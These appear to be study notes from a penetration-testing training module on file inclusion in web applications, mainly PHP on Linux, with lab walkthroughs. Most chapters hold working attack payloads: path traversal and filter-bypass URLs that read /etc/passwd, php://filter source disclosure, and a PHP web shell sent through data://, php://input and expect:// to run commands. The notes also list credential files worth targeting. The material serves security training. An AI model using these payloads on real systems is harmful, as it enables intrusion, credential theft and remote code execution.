# 📂 File Inclusion  
*Explore the hidden gateways within web applications where unguarded file paths become portals for intrusion and control.*

> *“Beware the doors left ajar — through them, the shadows creep silently into the heart of the system.”*

---

### 🔶 Chapter 1: Intro to File Inclusions
- Local File Inclusion (LFI)
- Examples of Vulnerable Code
- Read vs Execute
### 🟠 Chapter 2: Local File Inclusion (LFI)
- Basic LFI
- Path Traversal
- Filename Prefix
- Appended Extensions
- Second-Order Attacks
### 🟡 Chapter 3: Basic Bypasses
- Non-Recursive Path Traversal Filters
- Encoding
- Approved Paths
- Appended Extension
- Path Truncation
- Null Bytes
### 🟢 Chapter 4: PHP Filters
- Input Filters
- Fuzzing for PHP Files
- Standard PHP Inclusion
- Source Code Disclosure
### 🔵 Chapter 5: PHP Wrappers (RCE)
- Data Wrapper
- Input Wrapper
- Expect Wrapper

---

<details>
<summary><h2>🔶 Intro to File Inclusions</h2></summary>

Many modern back-end languages (PHP, JavaScript, Java) use HTTP parameters to specify what is shown on the page, enabling **dynamic web pages**, reducing script size, and simplifying code. A parameter specifies which resource is displayed — e.g. `/index.php?page=about`, where `index.php` sets static content (header/footer) and pulls dynamic content from `about.php`. If these functionalities are **not securely coded**, an attacker can manipulate the parameter to display any local file on the server — a **Local File Inclusion (LFI)** vulnerability.

LFI can lead to:

| Impact | Consequence |
|---|---|
| **Source code disclosure** | Test leaked code for further (unknown) vulnerabilities |
| **Sensitive data exposure** | Enumerate the server, leak credentials/keys for direct access |
| **Remote code execution** | Under specific conditions, compromise the entire back-end |

<details>
<summary><h3>Local File Inclusion (LFI)</h3></summary>

The most common place to find LFI is in **templating engines**. To keep the application consistent across pages, a templating engine renders the common static parts (header, nav bar, footer) and dynamically loads the content that changes between pages — otherwise every page would need editing whenever a static part changes.

A common pattern is a `?language` GET parameter: changing the language (e.g. `?language=es`) may change the directory the application loads pages from (e.g. `/en/` or `/es/`). If the attacker controls the path being loaded, it may be possible to read other files and potentially reach remote code execution.

</details>

<details>
<summary><h3>Examples of Vulnerable Code</h3></summary>

File Inclusion vulnerabilities occur across popular web servers and frameworks (PHP, NodeJS, Java, .NET). Each has a slightly different approach to including local files, but all share one thing: **loading a file from a specified path**.

> **Note:** This module focuses on **PHP web applications on a Linux back-end**, but most techniques work on other frameworks.

**PHP** — `include()` loads a local or remote file. If the path comes from a user-controlled parameter without filtering/sanitization, it is vulnerable:

```php
if (isset($_GET['language'])) {
    include($_GET['language']);
}
```

> The same applies to `include_once()`, `require()`, `require_once()`, `file_get_contents()`, and others.

**NodeJS** — a GET parameter controls what data is written to the page:

```javascript
if(req.query.language) {
    fs.readFile(path.join(__dirname, req.query.language), function (err, data) {
        res.write(data);
    });
}
```

The Express.js `render()` function taking the parameter from the **URL path** (e.g. `/about/en`):

```javascript
app.get("/about/:language", function(req, res) {
    res.render(`/${req.params.language}/about.html`);
});
```

**Java** — using the `include` function:

```jsp
<c:if test="${not empty param.language}">
    <jsp:include file="<%= request.getParameter('language') %>" />
</c:if>
```

The `import` function may render a local file or a URL:

```jsp
<c:import url="<%= request.getParameter('language') %>"/>
```

**.NET** — `Response.WriteFile` takes a file path and writes its content to the response:

```cs
@if (!string.IsNullOrEmpty(HttpContext.Request.Query['language'])) {
    <% Response.WriteFile("<% HttpContext.Request.Query['language'] %>"); %> 
}
```

The `@Html.Partial()` function renders the specified file into the template:

```cs
@Html.Partial(HttpContext.Request.Query['language'])
```

The `include` function may render local files or remote URLs, and may also **execute** them:

```cs
<!--#include file="<% HttpContext.Request.Query['language'] %>"-->
```

</details>

<details>
<summary><h3>Read vs Execute</h3></summary>

The critical distinction: some functions only **read** file content, while others also **execute** the file. Some allow **remote URLs**, others only local files. Executing files may lead to code execution; reading only discloses source code.

| Function | Read Content | Execute | Remote URL |
|---|:---:|:---:|:---:|
| **PHP** | | | |
| `include()` / `include_once()` | ✅ | ✅ | ✅ |
| `require()` / `require_once()` | ✅ | ✅ | ❌ |
| `file_get_contents()` | ✅ | ❌ | ✅ |
| `fopen()` / `file()` | ✅ | ❌ | ❌ |
| **NodeJS** | | | |
| `fs.readFile()` | ✅ | ❌ | ❌ |
| `fs.sendFile()` | ✅ | ❌ | ❌ |
| `res.render()` | ✅ | ✅ | ❌ |
| **Java** | | | |
| `include` | ✅ | ❌ | ❌ |
| `import` | ✅ | ✅ | ✅ |
| **.NET** | | | |
| `@Html.Partial()` | ✅ | ❌ | ❌ |
| `@Html.RemotePartial()` | ✅ | ❌ | ✅ |
| `Response.WriteFile()` | ✅ | ❌ | ❌ |
| `include` | ✅ | ✅ | ✅ |

> Even read-only disclosure is critical: leaked source may reveal other vulnerabilities, database keys, admin credentials, or other sensitive information.

</details>

</details>

<details>
<summary><h2>🟠 Local File Inclusion (LFI)</h2></summary>

Exploiting File Inclusion to read the content of local files on the back-end server. Two common readable files present on most servers:

| OS | File |
|---|---|
| Linux | `/etc/passwd` |
| Windows | `C:\Windows\boot.ini` |

<details>
<summary><h3>Basic LFI</h3></summary>

A web app lets users switch language (English/Spanish). Selecting Spanish sets a `language` parameter to the loaded file:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=es.php
```

</td></tr>
</table>

If the app is including a file into the page, the parameter can be swapped to read a different local file by its **absolute path**:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=/etc/passwd
```

</td></tr>
</table>

This works directly when the whole input is passed into `include()` with no additions:

```php
include($_GET['language']);
```

</details>

<details>
<summary><h3>Path Traversal</h3></summary>

When developers prepend a directory to the parameter, an absolute path fails:

```php
include("./languages/" . $_GET['language']);
```

`?language=/etc/passwd` → `./languages//etc/passwd` (does not exist). Bypass by **traversing directories** with `../` (parent directory) until reaching root `/`, then the absolute path:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=../../../../etc/passwd
```

</td></tr>
</table>

> Using `../` at root `/` keeps you at root — so adding `../` extra times never breaks the path (even 100 times).

> **Tip:** Find the **minimum** number of `../` that works — cleaner for reports/exploits. With `/var/www/html/` you are 3 directories from root, so `../../../` suffices.

> **Note:** PHP errors are enabled here for educational purposes only — production apps should never show them. All attacks work without relying on errors.

</details>

<details>
<summary><h3>Filename Prefix</h3></summary>

When input is appended after a **prefix string**:

```php
include("lang_" . $_GET['language']);
```

`../../../etc/passwd` → `lang_../../../etc/passwd` (invalid). Bypass by prefixing a `/` so the prefix is treated as a directory:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=/../../../etc/passwd
```

</td></tr>
</table>

> **Note:** May not always work (e.g. a `lang_/` directory may not exist). Prefixes can also break other techniques like PHP wrappers/filters or RFI.

</details>

<details>
<summary><h3>Appended Extensions</h3></summary>

When an extension is appended to the parameter (common, and restricts inclusion to PHP files):

```php
include($_GET['language'] . ".php");
```

`?language=/etc/passwd` → `/etc/passwd.php` (does not exist). Several bypass techniques for this are covered in later sections.

> **Exercise:** Try reading a PHP file (e.g. `index.php`) via LFI and observe whether you get its source code or whether it gets rendered as HTML instead.

</details>

<details>
<summary><h3>Second-Order Attacks</h3></summary>

A more advanced LFI where the malicious path is stored first, then used by a **different** functionality — hence *second order*.

Example: an app downloads an avatar via `/profile/$username/avatar.png`. Registering with a malicious username (`../../../etc/passwd`) **poisons** the database entry. Later, the avatar-download function uses the poisoned `username` to pull the target file instead.

Developers overlook this because they protect direct input (e.g. `?page`) but **trust values pulled from their own database**.

> **Approach:** Spot a function that pulls a file based on a value you *indirectly* control, then control that value to exploit it.

</details>

<details>
<summary><h3>Lab — /etc/passwd Disclosure</h3></summary>

Reading `/etc/passwd` via path traversal against the lab target:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=../../../../../../../../etc/passwd
```

</td></tr>
</table>

<table width="100%">
<tr><td> 📄 <b>Response — /etc/passwd (excerpt)</b> </td></tr>
<tr><td>

```
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:101:102:MySQL Server,,,:/nonexistent:/bin/false
barry:x:1000:1000::/home/barry:/bin/sh
```

</td></tr>
</table>

> The `barry` account (UID 1000, `/home/barry`) identifies a real interactive user on the back-end.

**Reading `/etc/passwd`** — tell real/interactive users from service accounts by two fields:

```
name:x:UID:GID:comment:home:SHELL
```

| Field | Real user | Service account |
|---|---|---|
| **Shell** (last) | `/bin/bash`, `/bin/sh` | `/usr/sbin/nologin`, `/bin/false` |
| **UID** (3rd) | `0` (root) or `1000+` (humans) | `1–999` (system/services) |

> Filter interactive accounts quickly: `grep -E 'sh$' passwd.txt` → leaves only lines ending in `bash`/`sh` (e.g. `root`, `barry`) — the candidates for access, SSH keys in `/home`, or credential reuse.

Reading the target flag file (full path `/usr/share/flags/flag.txt`) — note the path must point at the **file**, not just the directory:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=../../../../../../../../usr/share/flags/flag.txt
```

</td></tr>
</table>

```
HTB{...}
```

</details>

<details>
<summary><h3>Filename Enumeration (complementary)</h3></summary>

> **Note:** complementary material — `include()` reads **files**, not directories, so an LFI cannot `ls` a folder directly. If the module covers this formally later, relocate it there.

When the target filename is unknown, strategies to discover it:

**1. Read source/config to find referenced paths**

| File | Reveals |
|---|---|
| `/var/www/html/config.php` | Paths, DB credentials |
| `/etc/apache2/sites-enabled/000-default.conf` | DocumentRoot, site paths |
| `.htaccess`, `robots.txt` | Referenced files/directories |

**2. System files that hint indirectly**

| File | Use |
|---|---|
| `/proc/self/cmdline` | How the process was launched (paths, args) |
| `/proc/self/environ` | Environment variables (paths, sometimes secrets) |
| `/etc/passwd` | User homes → where to look (`.ssh/id_rsa`, `.bash_history`) |
| `~/.bash_history` | Previously used commands → filenames touched |

**3. Fuzzing filenames with a wordlist** (most common when no hints exist):

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -u 'http://TARGET/index.php?language=../../../../FUZZ'
```

</td></tr>
</table>

> Filter by response size — an existing file changes the response size vs. the standard error.

**4. Common names by context**

| Context | Candidates |
|---|---|
| CTF / labs | `flag.txt`, `flag`, `user.txt`, `root.txt` |
| Real apps | `config.php`, `db.php`, `.env`, `settings.py`, `wp-config.php`, `credentials.txt` |

</details>

</details>

<details>
<summary><h2>🟡 Basic Bypasses</h2></summary>

Web applications may apply protections against file inclusion, so normal LFI payloads may fail. Unless the app is properly secured against malicious input, these protections can often be bypassed.

<details>
<summary><h3>Non-Recursive Path Traversal Filters</h3></summary>

A basic filter is a **search-and-replace** that deletes `../` substrings to block path traversal:

```php
$language = str_replace('../', '', $_GET['language']);
```

Against this, `../../../../etc/passwd` has every `../` stripped → final path `./languages/etc/passwd` (fails). But the filter is **not recursive**: it runs once on the input and never re-checks the output. Feeding `....//`, the inner `../` is removed and the leftover collapses back to `../`:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=....//....//....//....//etc/passwd
```

</td></tr>
</table>

> After filtering, `....//` → `../`, restoring the traversal and reading `/etc/passwd`.

Other equivalent recursive payloads:

| Payload | Note |
|---|---|
| `....//` | removes inner `../`, leaves `../` |
| `..././` | same collapse effect |
| `....\/` | escape the forward slash |
| `....////` | extra forward slashes |

</details>

<details>
<summary><h3>Encoding</h3></summary>

Some filters block LFI characters like `.` or `/`. **URL encoding** the input may slip past the filter while still decoding back to the traversal string inside the vulnerable function. Core PHP filters on **≤ 5.3.4** were specifically vulnerable; custom filters on newer versions may still fall to this.

`../` URL-encoded becomes `%2e%2e%2f`:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%65%74%63%2f%70%61%73%73%77%64
```

</td></tr>
</table>

> **Note:** Encode **all** characters, dots included. Some encoders skip dots (treated as part of the URL scheme) — use Burp Decoder (`Encode as → URL`) to force full encoding.

> **Double encoding** the string again may bypass other filter types. See the **Command Injections** module for more blacklisted-character bypasses — the same techniques apply to LFI.

</details>

<details>
<summary><h3>Approved Paths</h3></summary>

Some apps use a **regex** to force the included file to sit under a specific directory:

```php
if(preg_match('/^\.\/languages\/.+$/', $_GET['language'])) {
    include($_GET['language']);
} else {
    echo 'Illegal path specified!';
}
```

Find the approved path by inspecting the requests the existing forms send, or by fuzzing web directories under the same path. Bypass by **starting the payload with the approved path**, then traversing out with `../`:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=./languages/../../../../etc/passwd
```

</td></tr>
</table>

> This may be combined with earlier filters — prefix the approved path, then URL-encode or use a recursive payload.

> **Note:** All techniques so far work with any LFI vulnerability, regardless of the back-end language or framework.

</details>

<details>
<summary><h3>Appended Extension</h3></summary>

When the app appends an extension (e.g. `.php`) to force the expected file type, **modern PHP cannot bypass it** — you are restricted to reading files of that extension (still useful for reading source code, covered next).

The two legacy techniques below (**Path Truncation**, **Null Bytes**) are obsolete on modern PHP and only work on **older servers (< 5.3 / 5.4)**, but may be the only bypass on legacy targets.

</details>

<details>
<summary><h3>Path Truncation</h3></summary>

**PHP < 5.3/5.4.** Defined strings had a max length of **4096 characters** (32-bit limitation); anything beyond was truncated. PHP also stripped trailing slashes and single dots from paths. Combined behaviors:

| Behavior | Effect |
|---|---|
| String > 4096 chars | truncated — appended `.php` is cut off |
| Trailing `/.` | removed → `/etc/passwd/.` = `/etc/passwd` |
| Multiple slashes | collapsed → `////etc/passwd` = `/etc/passwd` |
| Mid-path `/./` | ignored → `/etc/./passwd` = `/etc/passwd` |

Build a very long valid path so the appended `.php` falls past the 4096-char limit. Must **start with a non-existing directory**:

```
?language=non_existing_directory/../../../etc/passwd/./././././ [REPEATED ~2048 times]
```

Automate the string generation:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
echo -n "non_existing_directory/../../../etc/passwd/" && for i in {1..2048}; do echo -n "./"; done
```

</td></tr>
<tr><td colspan="2">

```bash
non_existing_directory/../../../etc/passwd/./././<SNIP>././././
```

</td></tr>
</table>

> Adding more `../` still lands in root, but then the full length must be calculated so only `.php` is truncated and not `/etc/passwd`. The `./` repetition method is easier.

</details>

<details>
<summary><h3>Null Bytes</h3></summary>

**PHP < 5.5** was vulnerable to **null byte injection**: a null byte (`%00`) terminates the string, so anything after it is ignored. This mirrors how strings are null-terminated in low-level memory (Assembly/C/C++).

End the payload with `%00` so the appended `.php` is discarded:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=/etc/passwd%00
```

</td></tr>
</table>

> Final path becomes `/etc/passwd%00.php` → truncated at the null byte → `/etc/passwd`, bypassing the appended extension.

</details>

</details>

<details>
<summary><h2>🟢 PHP Filters</h2></summary>

PHP web applications (including frameworks like Laravel or Symfony) expose **PHP Wrappers** that access different I/O streams at the application level (standard input/output, file descriptors, memory streams). As penetration testers, we can abuse these wrappers through an LFI to **read PHP source code** or even **execute system commands** — useful for LFI and also for other attacks like XXE.

This chapter covers basic **PHP filters** to read PHP source code; wrappers for remote code execution are covered next.

<details>
<summary><h3>Input Filters</h3></summary>

PHP filters transform stream data while a stream is being read. The filter wrapper is accessed via the `php://filter/` scheme. Key parameters:

| Parameter | Role |
|---|---|
| `resource` | **Required** — the stream to filter (e.g. a local file) |
| `read` | the filter to apply on the resource |

Four filter families exist — **String**, **Conversion**, **Compression**, **Encryption**. The one useful for LFI is `convert.base64-encode` (a **Conversion** filter): it base64-encodes the target so it is returned as data instead of being executed/rendered.

</details>

<details>
<summary><h3>Fuzzing for PHP Files</h3></summary>

First, enumerate available PHP pages with a tool like `ffuf` or `gobuster`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
ffuf -w /opt/useful/seclists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ \
  -u http://<TARGET_IP>:<PORT>/FUZZ.php
```

</td></tr>
<tr><td colspan="2">

```
index     [Status: 200, Size: 2652, Words: 690, Lines: 64]
config    [Status: 302, Size: 0, Words: 1, Lines: 1]
```

</td></tr>
</table>

> **Tip:** With LFI access we are **not restricted to HTTP 200** — scan for all codes (`301`, `302`, `403` …); their source code is still readable.

> After reading a file, scan it for other referenced PHP files and read those too, until most of the source is mapped. Starting from `index.php` works, but fuzzing may reveal files not referenced anywhere.

</details>

<details>
<summary><h3>Standard PHP Inclusion</h3></summary>

Including a `.php` file through LFI **executes** it and renders it as HTML, instead of showing its source. Including `config.php` (extension appended by the app):

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=config
```

</td></tr>
</table>

> Result is **empty** — `config.php` only sets up configuration and renders no HTML.

Executing included PHP is useful in some cases (e.g. reaching local PHP pages via SSRF), but usually the **source code** is the target, as it reveals credentials, keys, and references. This is especially important with **appended `.php` extensions**, where inclusion is restricted to PHP files — the `base64` filter returns the encoded source instead of executing it.

> **Note:** The same applies to non-PHP languages, **as long as the vulnerable function executes files**. If it only reads, the source is returned directly with no filter needed — see the functions table in Chapter 1.

</details>

<details>
<summary><h3>Source Code Disclosure</h3></summary>

Read a PHP file's source with `convert.base64-encode` on `read` and the target on `resource`:

<table width="100%">
<tr><td> 🎯 <b>Payload</b> </td></tr>
<tr><td>

```
php://filter/read=convert.base64-encode/resource=config
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=php://filter/read=convert.base64-encode/resource=config
```

</td></tr>
</table>

> **Note:** Leave the resource file **at the end** — the `.php` extension is appended automatically, making the resource `config.php`.

Unlike plain LFI (empty result), the filter returns an encoded string. Decode it to get the source:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
echo 'PD9waHAK...SNIP...KICB9Ciov' | base64 -d
```

</td></tr>
<tr><td colspan="2">

```php
...SNIP...
if ($_SERVER['REQUEST_METHOD'] == 'GET' && realpath(__FILE__) == realpath($_SERVER['SCRIPT_FILENAME'])) {
  header('HTTP/1.0 403 Forbidden', TRUE, 403);
  die(header('location: /index.php'));
}
...SNIP...
```

</td></tr>
</table>

> **Tip:** Copy the **entire** base64 string or it won't fully decode — view the page source to grab all of it.

Now investigate the source for credentials/DB keys and identify further PHP references to disclose.

<details>
<summary><h4>Lab — Reading php.ini via base64 filter</h4></summary>

Real-world example reading the PHP config file (`php.ini`) through the base64 filter:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl "http://<TARGET_IP>:<PORT>/index.php?language=php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini"
```

</td></tr>
<tr><td colspan="2">

```html
<!-- ...the base64 blob is embedded inside the page's History/CONTAINERS div... -->
W1BIUF0KCjs7Ozs7Ozs7Ozs7Ozs7Ozs7OzsKOyBBYm91dCBwaHAuaW5pICAgOwo7...SNIP...
```

</td></tr>
</table>

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
echo 'W1BIUF0KCjs7...SNIP...' | base64 -d
```

</td></tr>
<tr><td colspan="2">

```ini
[PHP]
...SNIP...
extension=expect
```

</td></tr>
</table>

> The decoded `php.ini` reveals enabled extensions — e.g. `extension=expect` indicates the **`expect://`** wrapper is available, which enables command execution (covered in the next chapter).

</details>

</details>

</details>

<details>
<summary><h2>🔵 PHP Wrappers (RCE)</h2></summary>

Beyond disclosing files, file inclusion can be used to **execute code** on the back-end and gain control of the server.

The method depends on the back-end language/framework and the vulnerable function's capabilities. Two broad approaches:

| Approach | How |
|---|---|
| **Indirect (enumeration)** | Harvest credentials (e.g. a DB password in `config.php` reused as a user password) or SSH private keys (`~/.ssh/id_rsa` with loose read perms) → log in via SSH |
| **Direct (wrappers)** | Abuse the vulnerable function itself for RCE, with no reliance on enumerated data — covered below with PHP wrappers |

The three most common PHP wrappers for direct command execution through LFI are **`data://`**, **`php://input`**, and **`expect://`**.

<details>
<summary><h3>Data Wrapper</h3></summary>

The `data://` wrapper includes external data, **including PHP code**. It is only available when **`allow_url_include = On`** in the PHP configuration.

**1. Confirm `allow_url_include`** — read `php.ini` through the LFI (base64-encoded, via cURL to capture the long output) and grep the decoded result:

> Config path: `/etc/php/X.Y/apache2/php.ini` (Apache) or `/etc/php/X.Y/fpm/php.ini` (Nginx). Try the latest PHP version first, then earlier ones.

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl "http://<TARGET_IP>:<PORT>/index.php?language=php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini" \
  | grep -oP '(?<=Containers</h2>).*' # grab the base64 blob
echo 'W1BIUF0KCjs7...SNIP...4KO2ZmaS5wcmVsb2FkPQo=' | base64 -d | grep allow_url_include
```

</td></tr>
<tr><td colspan="2">

```
allow_url_include = On
```

</td></tr>
</table>

> `allow_url_include` is **not enabled by default**, but required for the `data://` and `php://input` wrappers and for any RFI attack. Some apps (certain WordPress plugins/themes) need it, so it is not uncommon to find it on.

**2. RCE** — base64-encode a web shell, URL-encode it, and pass it via `data://text/plain;base64,`, with the command in `&cmd=`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
echo '<?php system($_GET["cmd"]); ?>' | base64
```

</td></tr>
<tr><td colspan="2">

```
PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://<TARGET_IP>:<PORT>/index.php?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id
```

</td></tr>
</table>

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl -s 'http://<TARGET_IP>:<PORT>/index.php?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id' | grep uid
```

</td></tr>
<tr><td colspan="2">

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Input Wrapper</h3></summary>

The `php://input` wrapper also includes external input and executes PHP code, but the payload is sent as the **POST request body** — so the vulnerable parameter must accept **POST**. It also depends on `allow_url_include`.

Send the web shell as POST data; pass the command as a GET parameter:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl -s -X POST --data '<?php system($_GET["cmd"]); ?>' "http://<TARGET_IP>:<PORT>/index.php?language=php://input&cmd=id" | grep uid
```

</td></tr>
<tr><td colspan="2">

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

</td></tr>
</table>

> **Note:** Passing the command via GET needs the vulnerable function to accept GET too (i.e. `$_REQUEST`). If it is POST-only, hardcode the command in the payload instead of a dynamic shell — e.g. `<?php system('id'); ?>`.

</details>

<details>
<summary><h3>Expect Wrapper</h3></summary>

The `expect://` wrapper runs commands **directly** through URL streams — no web shell needed, as it is designed for command execution. It is an **external** extension that must be installed/enabled on the back-end (some apps rely on it).

Check it is loaded the same way as `allow_url_include`, grepping the decoded `php.ini` for `expect`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
echo 'W1BIUF0KCjs7...SNIP...4KO2ZmaS5wcmVsb2FkPQo=' | base64 -d | grep expect
```

</td></tr>
<tr><td colspan="2">

```
extension=expect
```

</td></tr>
</table>

> `extension=expect` means the server is **configured to attempt** to load `expect` — it does not guarantee it is functional at runtime. Confirm by actually executing a command:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl -s "http://<TARGET_IP>:<PORT>/index.php?language=expect://id" | grep uid
```

</td></tr>
<tr><td colspan="2">

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

</td></tr>
</table>

> The `phar` and `zip` wrappers (for apps with file uploads) are covered in upcoming chapters. The `expect` module is also used with XXE in the **Web Attacks** module.

</details>

<details>
<summary><h3>Lab — RCE via php://input to flag</h3></summary>

Real capture: POST a web shell through `php://input`, list `/` to find the flag file, then read it.

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl -s -X POST "http://<TARGET_IP>:<PORT>/index.php?language=php://input" \
  --data "<?php system('ls -la /'); ?>"
```

</td></tr>
<tr><td colspan="2">

```
total 4
drwxr-xr-x.    1 root root  39 Dec 14 16:46 .
-rw-r--r--.    1 root root  32 Mar 24  2022 37809e2f8952f06139011994726d9ef1.txt
...SNIP...
```

</td></tr>
</table>

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
curl -s -X POST "http://<TARGET_IP>:<PORT>/index.php?language=php://input" \
  --data "<?php system('cat /37809e2f8952f06139011994726d9ef1.txt'); ?>"
```

</td></tr>
<tr><td colspan="2">

```
HTB{...}
```

</td></tr>
</table>

</details>

</details>
